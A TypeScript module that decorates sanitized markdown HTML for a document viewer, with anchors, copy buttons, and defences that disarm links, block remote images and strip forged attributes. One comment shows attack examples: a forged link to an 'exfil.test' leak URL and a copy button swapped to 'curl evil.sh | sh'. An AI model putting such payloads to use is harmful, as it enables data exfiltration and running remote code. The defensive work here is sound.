// Turning a markdown file into the body the viewer shows (P2-E16-02, §5.30).
//
// Everything here runs AFTER `renderMarkdown` — that module owns `marked` and
// DOMPurify and nothing else may import either (`markdown.test.tsx` asserts
// it). This is the layer §5.30 asks for on top of the sanitized HTML: heading
// anchors and an outline, a language label and a copy button on code fences,
// front matter as a chip, wide tables in their own scroll container, and the
// two security decorations — remote images become click-to-load chips, and
// every link becomes inert until our own handler decides what it means.
//
// IT DECORATES AN INERT FRAGMENT, NOT THE LIVE PAGE, and that is load-bearing
// rather than tidy. Setting `innerHTML` on an element that is IN the document
// starts fetching every `src` on the spot; the CSP would refuse them, but "the
// request was blocked" and "the request was never made" are different
// promises, and §5.30 makes the second one ("a tracking pixel in a markdown
// file is both a beacon and a read-receipt canary"). A `<template>`'s contents
// live in an inert document with no browsing context, so nothing loads while
// we work — by the time the nodes reach the page the `<img>` elements are
// gone.
import { DOC_DECORATION, stripDecorationNamespace } from './decoration-guard';
import { TASK_GLYPH } from './markdown';
import { linkCodeWebAddresses } from './markdown-links';
import { docImageMime, docImageUrl } from '../../../shared/doc-image';

export interface OutlineEntry {
  readonly id: string;
  readonly text: string;
  /** 1-6, straight off the tag */
  readonly level: number;
}

/** Copy the viewer supplies, so this module holds no English. */
export interface DecorationLabels {
  copy: string;
  /** "Image", the chip's own word */
  image: string;
  openInBrowser: string;
  /** "Media not shown", for a `<video>`/`<audio>` we refuse to fetch */
  mediaOmitted: string;
}

export interface DecorateResult {
  /** the decorated nodes, still inert — the caller adopts them */
  readonly fragment: DocumentFragment;
  readonly outline: readonly OutlineEntry[];
}

/** What `splitFrontMatter` found. */
export interface FrontMatterSplit {
  /** the YAML between the fences, without them — undefined when there is none */
  readonly frontMatter?: string;
  /** the document with the front matter removed */
  readonly body: string;
}

/**
 * Peel a YAML front-matter block off the top of a document.
 *
 * §5.30: "YAML front matter as a collapsed metadata chip, not an `<hr>` and a
 * line of garbage" — which is what `marked` does with it, because `---` on its
 * own line is a horizontal rule and the next line is a setext heading.
 *
 * The rules are jekyll's, and tight on purpose: the opening fence must be the
 * FIRST line, and the closing fence must be a line of exactly `---` (or `...`,
 * which YAML also ends a document with). Anything looser starts eating the
 * `---` separators people put between sections.
 */
export function splitFrontMatter(text: string): FrontMatterSplit {
  const match = /^---\r?\n/.exec(text);
  if (!match) return { body: text };
  const rest = text.slice(match[0].length);
  const close = /^(?:---|\.\.\.)[ \t]*\r?(?:\n|$)/m.exec(rest);
  if (!close || close.index === undefined) return { body: text };
  return {
    frontMatter: rest.slice(0, close.index).replace(/\r?\n$/, ''),
    body: rest.slice(close.index + close[0].length),
  };
}

/**
 * A heading's anchor id.
 *
 * GitHub's algorithm, which is the one every markdown file in this repository
 * was written against: lower-case, drop everything that is not a word
 * character, a space or a hyphen, then spaces become hyphens. Getting this
 * wrong does not break a link — it breaks EVERY cross-document link, silently,
 * because a `#missing-anchor` just scrolls nowhere.
 */
export function slugify(text: string): string {
  return text
    .trim()
    .toLowerCase()
    .replace(/[^\p{L}\p{N} \-_]/gu, '')
    // Each space becomes ONE hyphen, and runs are NOT collapsed. That is
    // GitHub's behaviour and it is why `5.30 Document viewer — rendered` is
    // `530-document-viewer--rendered`: the em dash was deleted by the line
    // above and the two spaces that surrounded it both survive. Collapsing
    // here would break every anchor into a heading that contains punctuation,
    // which in this repository is most of them.
    .replace(/\s/g, '-');
}

/** Ids must be unique in a document; GitHub suffixes repeats with -1, -2, … */
function uniqueId(base: string, seen: Map<string, number>): string {
  const root = base.length > 0 ? base : 'section';
  const n = seen.get(root) ?? 0;
  seen.set(root, n + 1);
  return n === 0 ? root : `${root}-${n}`;
}

/** Headings get ids and a click-to-copy anchor; the outline falls out of it. */
export function decorateHeadings(root: ParentNode): OutlineEntry[] {
  const seen = new Map<string, number>();
  const outline: OutlineEntry[] = [];
  for (const h of root.querySelectorAll('h1, h2, h3, h4, h5, h6')) {
    const text = (h.textContent ?? '').trim();
    const id = uniqueId(slugify(text), seen);
    h.setAttribute('id', id);
    h.classList.add('doc-heading');
    outline.push({ id, text, level: Number(h.tagName.slice(1)) });
  }
  return outline;
}

/**
 * The language of a fence, from the class `marked` writes (`language-ts`).
 *
 * Exported because "what does the label say for an unfenced block" is the kind
 * of thing that deserves a test rather than an eyeball.
 */
export function fenceLanguage(code: Element | null): string {
  if (!code) return '';
  for (const cls of code.classList) {
    if (cls.startsWith('language-')) return cls.slice('language-'.length);
  }
  return '';
}

/**
 * Fenced code gets a header: the language, and a copy button.
 *
 * "you copy the command it just gave you" (§5.30). The button carries no text
 * of the code — the click handler reads it off the `<pre>` at the moment of
 * the click, so a re-render cannot leave a button copying a stale snippet.
 */
export function decorateCodeFences(root: ParentNode, labels: DecorationLabels): void {
  for (const pre of [...root.querySelectorAll('pre')]) {
    const doc = pre.ownerDocument;
    const wrap = doc.createElement('div');
    wrap.className = 'doc-code';
    const head = doc.createElement('div');
    head.className = 'doc-code-head';
    const lang = doc.createElement('span');
    lang.className = 'doc-code-lang';
    lang.textContent = fenceLanguage(pre.querySelector('code'));
    const copy = doc.createElement('button');
    copy.type = 'button';
    copy.className = 'doc-code-copy';
    copy.textContent = labels.copy;
    copy.setAttribute('data-doc-copy', '');
    head.append(lang, copy);
    pre.replaceWith(wrap);
    wrap.append(head, pre);
  }
}

/** Wide tables scroll in their own container, not the document (§5.30). */
export function decorateTables(root: ParentNode): void {
  for (const table of [...root.querySelectorAll('table')]) {
    const wrap = table.ownerDocument.createElement('div');
    wrap.className = 'doc-table-wrap';
    // `tabindex` because a scroll container that only a mouse can reach is not
    // reachable: a keyboard user needs to be able to focus it to scroll it.
    wrap.setAttribute('tabindex', '0');
    wrap.setAttribute('role', 'group');
    table.replaceWith(wrap);
    wrap.append(table);
  }
}

/**
 * GFM task lists — agents write plans as `- [ ]`, so this is most of them.
 *
 * IT LOOKS FOR A GLYPH, NOT AN `<input>` (#612). It used to find
 * `input[type="checkbox"]`, force `disabled` on it and class the `<li>` — but
 * `input` is now in `SANITIZE_CONFIG.FORBID_TAGS`, and `marked`'s own
 * task-list checkbox is drawn as a `☐`/`☑` character before the sanitizer runs
 * (`TaskListGlyphRenderer`). That deleted the belt-and-braces `disabled` line
 * along with the element it braced — no bad thing, since there is no longer an
 * element that could be interactive — but it ALSO stopped this pass finding
 * anything, which left the list with its bullet AND a glyph. `list-style: none`
 * on `.doc-task-list` is what removes the bullet, so this has to keep working.
 *
 * IT READS THE ITEM'S OWN LEADING TEXT, and both halves of that are load-bearing
 * because the pass it replaced got them for free — `box.closest('li')` is
 * always the innermost item, and always the item the marker belongs to.
 *
 *  - NOT `textContent`, which reaches into descendants: an outer `<li>` whose
 *    first SUB-item is a task would match on its child's marker and lose the
 *    bullet it should keep.
 *  - BUT THROUGH A `<p>`, because `marked` renders a LOOSE list — one with a
 *    blank line anywhere in it — as `<li><p>☐ one</p></li>`, and a blank line
 *    between two items makes every item in that list loose. Reading only a
 *    direct text child would have decorated tight checklists and quietly left
 *    loose ones with their bullet AND a glyph, which is the exact failure this
 *    whole change exists to avoid. Found in review; `document-render.test.ts`
 *    pins both shapes.
 *
 * Content typing a `☐` as the first character of a list item gets the same
 * class, and that is fine: the effect is a missing bullet on that list — the
 * class goes on the parent, so one forged glyph unbullets its siblings too,
 * exactly as a forged `<input type="checkbox">` did before. There is no
 * protocol here for content to speak — unlike `doc-` DATA attributes, which
 * handlers read back off the DOM and `stripDecorationNamespace` therefore takes
 * away first.
 */
export function decorateTaskLists(root: ParentNode): void {
  for (const li of root.querySelectorAll('li')) {
    // The tight form (`<li>☐ one`) or the loose one (`<li><p>☐ one`), and
    // nothing else: a first child that is neither is not a task item.
    const first = li.firstChild;
    const text = first?.nodeType === Node.TEXT_NODE ? first : lead(first);
    const glyph = text?.nodeValue?.trimStart()[0];
    if (glyph !== TASK_GLYPH.checked && glyph !== TASK_GLYPH.unchecked) continue;
    li.classList.add('doc-task');
    li.parentElement?.classList.add('doc-task-list');
  }
}

/** the leading text node of a loose item's wrapping `<p>`, if that is what this is */
function lead(node: ChildNode | null): ChildNode | null {
  if (node?.nodeName !== 'P') return null;
  const inner = node.firstChild;
  return inner?.nodeType === Node.TEXT_NODE ? inner : null;
}

/**
 * The chip that stands in for a picture we do not show.
 *
 * Exported because there are two moments a chip is wanted: when the decoration
 * decides not to offer an `<img>` at all (a remote source, a scheme nobody
 * allowed), and LATER, when one we did offer fails to load — out of scope,
 * missing, not really a picture — and the viewer swaps it for this rather than
 * leaving a broken-image glyph (`chipForFailedImage`).
 */
export function imageChip(
  doc: Document,
  src: string,
  alt: string,
  labels: DecorationLabels
): HTMLElement {
  const chip = doc.createElement('span');
  chip.className = 'doc-image-chip';
  chip.setAttribute('title', src);
  const icon = doc.createElement('span');
  icon.className = 'doc-image-icon';
  icon.setAttribute('aria-hidden', 'true');
  icon.textContent = '▣';
  const name = doc.createElement('span');
  name.className = 'doc-image-name';
  name.textContent = alt.trim().length > 0 ? alt : (src.split(/[\\/]/).pop() ?? labels.image);
  chip.append(icon, name);
  if (/^https?:/i.test(src)) {
    const open = doc.createElement('button');
    open.type = 'button';
    open.className = 'doc-image-open';
    open.textContent = labels.openInBrowser;
    open.setAttribute('data-doc-external', src);
    chip.append(open);
  }
  return chip;
}

/** A `width` a document may ask for: plain pixels, nothing else. */
const IMAGE_WIDTH_RE = /^[1-9]\d{0,3}$/;

/**
 * A LOCAL picture is shown; every other image becomes a chip. Either way the
 * document's own `<img>` is DELETED.
 *
 * §5.30, both halves. "CSP stays `'self'`, so remote images do not load — they
 * render as a click-to-load chip": a tracking pixel is a beacon and a
 * read-receipt, so an http(s) source is never fetched, and the chip's button
 * opens it in the browser — which is what "load it" can honestly mean. And
 * "Local images are served through a scoped protocol handler": a source that
 * is a PATH (`classify` answers `relative`, with the path resolved against the
 * document) and is a picture by name gets a NEW `<img>` pointing at
 * `shared/doc-image.ts`'s scheme, which main answers only for a file the read
 * scope allows. v1 gave a local image the chip too, because that handler did
 * not exist; #1080 built it.
 *
 * A NEW ELEMENT, NOT THE DOCUMENT'S. Nothing the document wrote on its `<img>`
 * survives except the alt text and a plain pixel `width` — a hand-sized
 * screenshot is the one thing real READMEs do with a bare `<img>`. `height` is
 * dropped: the stylesheet keeps the aspect ratio, and `markdown.tsx` records
 * what `<img width="1" height="4000">` does to a page.
 *
 * WITHOUT `classify` — the direct callers and their tests — everything is a
 * chip, which is the safe reading of "I was not told where this document is".
 */
export function decorateImages(
  root: ParentNode,
  labels: DecorationLabels,
  classify?: (href: string | null) => { kind: string; target: string }
): void {
  for (const img of [...root.querySelectorAll('img')]) {
    const doc = img.ownerDocument;
    const src = img.getAttribute('src') ?? '';
    const alt = img.getAttribute('alt') ?? '';
    const where = classify?.(src);
    if (where?.kind !== 'relative' || !docImageMime(where.target)) {
      img.replaceWith(imageChip(doc, src, alt, labels));
      continue;
    }
    const picture = doc.createElement('img');
    picture.className = 'doc-image';
    picture.setAttribute('src', docImageUrl(where.target));
    picture.setAttribute('alt', alt);
    // What the fallback chip is built from, should the load fail. In OUR
    // namespace, so a document cannot arrive with one already filled in.
    picture.setAttribute('data-doc-image-src', src);
    const width = img.getAttribute('width') ?? '';
    if (IMAGE_WIDTH_RE.test(width)) {
      // Kept apart from the `width` attribute itself, which `sizeImage` also
      // writes: this is what the DOCUMENT asked for, and it always wins.
      picture.setAttribute('data-doc-image-width', width);
      picture.setAttribute('width', width);
    }
    sizeImage(picture, imageSizes.get(picture.getAttribute('src') ?? ''));
    img.replaceWith(picture);
  }
}

/**
 * Swap a picture that failed to load for the chip it would otherwise have been.
 *
 * Out of scope, gone, too large, or a text file with a `.png` name — main says
 * which in its log, and the reader gets the same honest chip a remote image
 * gets instead of a broken-image glyph. Answers false for anything that is not
 * one of our own `<img>`s, so a stray `error` event changes nothing.
 */
export function chipForFailedImage(target: EventTarget | null, labels: DecorationLabels): boolean {
  const img = target as HTMLElement | null;
  if (!img || img.nodeName !== 'IMG' || !img.classList?.contains('doc-image')) return false;
  img.replaceWith(
    imageChip(
      img.ownerDocument,
      img.getAttribute('data-doc-image-src') ?? '',
      img.getAttribute('alt') ?? '',
      labels
    )
  );
  return true;
}

/**
 * The size each picture loaded at, by the URL it was asked for with.
 *
 * WHY IT IS REMEMBERED AT ALL. A fresh `<img>` is zero pixels tall until its
 * bytes arrive, and the viewer puts the reader back where they were the moment
 * the body is replaced — so a document with pictures above the reader would
 * collapse, clamp the scroll position, and grow back with the reader somewhere
 * else. A chip had its height immediately; a picture does not. Writing the
 * last known size onto the new element as `width`/`height` gives Chromium an
 * aspect ratio to lay out with before anything loads.
 *
 * MODULE-LEVEL, not read off the outgoing DOM, because the outgoing DOM is only
 * there for one of the cases: a live re-render has a predecessor to copy from,
 * but a toggle back from Source and a second visit to a document do not.
 *
 * Bounded by being emptied — a size is a hint, and losing every hint costs one
 * jump on the next render, not a wrong picture.
 */
const imageSizes = new Map<string, { w: number; h: number }>();
const MAX_REMEMBERED_IMAGES = 500;

/** Write `size` onto a picture, under the width the document asked for if any. */
function sizeImage(img: Element, size: { w: number; h: number } | undefined): void {
  if (!size) return;
  const asked = Number(img.getAttribute('data-doc-image-width'));
  const width = asked > 0 ? asked : size.w;
  img.setAttribute('width', String(width));
  img.setAttribute('height', String(Math.round((width * size.h) / size.w)));
}

/**
 * A picture loaded: remember its size, and correct the element to it.
 *
 * CORRECTED, not merely recorded. The size written at render time is the one
 * the picture had LAST time, and an agent that regenerates a chart at three
 * times the width must not have it pinned at the old one — so the moment the
 * new bytes are in, the element says what they actually are. Left on the
 * element afterwards, rather than removed, because dockview moving a viewer
 * into its own window makes the picture load again, and the room has to still
 * be there while it does.
 *
 * Answers false for anything that is not one of our own loaded `<img>`s.
 */
export function rememberImageSize(target: EventTarget | null): boolean {
  const img = target as HTMLImageElement | null;
  if (!img || img.nodeName !== 'IMG' || !img.classList?.contains('doc-image')) return false;
  const src = img.getAttribute('src');
  if (!src || !(img.naturalWidth > 0) || !(img.naturalHeight > 0)) return false;
  if (imageSizes.size >= MAX_REMEMBERED_IMAGES && !imageSizes.has(src)) imageSizes.clear();
  const size = { w: img.naturalWidth, h: img.naturalHeight };
  imageSizes.set(src, size);
  sizeImage(img, size);
  return true;
}

/** Forget every remembered size — the tests' reset, and nothing else's. */
export function forgetImageSizes(): void {
  imageSizes.clear();
}

/**
 * Anything that would fetch on its own is removed outright.
 *
 * `<video>`, `<audio>` and their `<source>` children survive DOMPurify's html
 * profile, and a `src` on any of them is a request the moment the node reaches
 * the page. There is no v1 story for playing media inside a document, so there
 * is nothing to weigh against deleting them.
 *
 * THAT FIRST SENTENCE IS NO LONGER TRUE OF THIS PIPELINE (#625). `audio`,
 * `video`, `source`, `track` and `picture` are in `SANITIZE_CONFIG.FORBID_TAGS`
 * now, and `iframe`, `embed` and `object` were never in the html profile at all
 * — so nothing this function looks for can reach it from `renderMarkdown`, and
 * the chip below fires on nothing the viewer opens. It was settled at the
 * profile because a pass here would have closed the VIEWER and left the feed and
 * the update dialog (which has no decoration pass at all) open; the argument is
 * written out in `markdown.tsx`'s seventh block.
 *
 * IT STAYS ANYWAY, and not out of sentiment: same status as the `style` line in
 * `decoration-guard.ts` — belt-and-braces for HTML that reaches a decoration
 * pass from anywhere but `renderMarkdown`, which is a thing this codebase has
 * had before. `document-render.test.ts` therefore calls it DIRECTLY with raw
 * markup, so deleting it still reds; a pipeline-level test would not notice.
 */
export function stripMedia(root: ParentNode, labels: DecorationLabels): void {
  for (const el of [...root.querySelectorAll('video, audio, iframe, embed, object')]) {
    const chip = el.ownerDocument.createElement('span');
    chip.className = 'doc-media-chip';
    chip.textContent = labels.mediaOmitted;
    el.replaceWith(chip);
  }
}

/**
 * Every link is disarmed and re-labelled for our own handler.
 *
 * THE `href` IS REMOVED — from every link, including the ones we will happily
 * open. A `preventDefault` in a click handler covers a plain click and nothing
 * else: middle-click, ctrl-click, "open in new window" from the context menu
 * and a keyboard Enter all navigate a live `href`, and a navigation inside the
 * viewer's own webContents is exactly what §5.30 forbids ("No in-app
 * navigation to remote content, ever"). Without an `href` there is nothing to
 * navigate to, and the intent lives in a data attribute only our handler
 * reads.
 *
 * `role="link"` and `tabindex` put the affordance back for a screen reader and
 * the keyboard; the component's handler answers Enter as well as click.
 */
export function decorateLinks(
  root: ParentNode,
  classify: (href: string | null) => { kind: string; target: string; hash?: string }
): void {
  for (const a of root.querySelectorAll('a')) {
    const decision = classify(a.getAttribute('href'));
    a.removeAttribute('href');
    a.removeAttribute('target');
    a.setAttribute('data-doc-link', decision.kind);
    if (decision.kind === 'blocked') {
      // Not a link at all — it renders as the text it always was, with no
      // affordance suggesting anything will happen, because nothing will.
      a.classList.add('doc-link-blocked');
      continue;
    }
    a.setAttribute('data-doc-target', decision.target);
    if (decision.hash) a.setAttribute('data-doc-hash', decision.hash);
    a.setAttribute('role', 'link');
    a.setAttribute('tabindex', '0');
    a.classList.add('doc-link', `doc-link-${decision.kind}`);
  }
}

/**
 * Take back the attributes and classes that are OURS — the viewer's half of the
 * shared guard.
 *
 * THE DECORATION IS A PROTOCOL, AND A DOCUMENT MUST NOT BE ABLE TO SPEAK IT.
 * Everything below writes `data-doc-*` attributes and `doc-*` classes that the
 * viewer's click handler then reads as instructions, so a file we did not write
 * can arrive with the answers already filled in:
 *
 *   <a href="javascript:…" data-doc-external="https://exfil.test/?leak">click</a>
 *
 * — which `decorateLinks` correctly classifies as `blocked` and renders inert,
 * and which the handler's earlier `[data-doc-external]` branch then opens in
 * the browser anyway. Same trick forges a link out of a `<span>`, and forges a
 * `.doc-code` wrapper around a hidden `<pre>` so that the copy button on a
 * fence reading `npm test` puts `curl evil.sh | sh` on the clipboard.
 *
 * The fix is not to reorder the handler's branches — it is that no attribute in
 * our namespace may survive from the input. Run FIRST, before anything writes
 * one.
 *
 * THE RULE, AND THE `style` LINE WITH IT, NOW LIVE IN `decoration-guard.ts`
 * (#465). They were written here, for this surface, with the justification in
 * this comment — and the feed, which has exactly the same DOM-as-protocol
 * design, silently did not get them. This function stays as the viewer's NAME
 * for the guard (it has callers and tests, and `decorateDocument`'s ordering
 * comment reads better with it); the implementation is shared, and the
 * namespace it takes back is `DOC_DECORATION`.
 */
export function stripOurNamespace(root: ParentNode): void {
  stripDecorationNamespace(root, DOC_DECORATION);
}

/**
 * Sanitized HTML in, decorated inert nodes out.
 *
 * The caller adopts `fragment` into the live container — see the header note
 * on why the work happens off-page.
 */
export function decorateDocument(
  html: string,
  labels: DecorationLabels,
  classifyHref: (href: string | null) => { kind: string; target: string; hash?: string },
  doc: Document = document
): DecorateResult {
  const template = doc.createElement('template');
  template.innerHTML = html;
  const content = template.content;
  // BEFORE anything writes one of ours — see the function's own note.
  stripOurNamespace(content);
  // Images and media next: every other pass is cosmetic, and if one of them
  // throws we still want the fetching elements gone.
  decorateImages(content, labels, classifyHref);
  stripMedia(content, labels);
  // A web address in code type becomes a link (#1665) BEFORE the link pass, so
  // that pass disarms and classifies it exactly like any other: the href goes,
  // `data-doc-link="external"` stays, and the viewer's own handler opens it.
  linkCodeWebAddresses(content);
  decorateLinks(content, classifyHref);
  const outline = decorateHeadings(content);
  decorateCodeFences(content, labels);
  decorateTables(content);
  decorateTaskLists(content);
  return { fragment: content, outline };
}
